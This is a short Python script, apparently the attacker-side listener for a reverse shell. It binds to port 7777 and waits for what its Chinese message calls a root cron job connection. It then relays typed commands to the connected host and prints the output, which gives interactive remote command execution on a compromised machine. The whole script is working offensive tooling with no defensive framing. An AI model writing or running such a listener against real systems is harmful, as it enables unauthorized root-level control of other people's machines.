import socket
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 7777))
s.listen(1)
print("等待root定时任务连接...")
conn, addr = s.accept()
while True:
    data = conn.recv(4096)
    if not data:break
    print(data.decode("utf-8","ignore"),end="")
    cmd = input()+"\n"
    conn.send(cmd.encode())
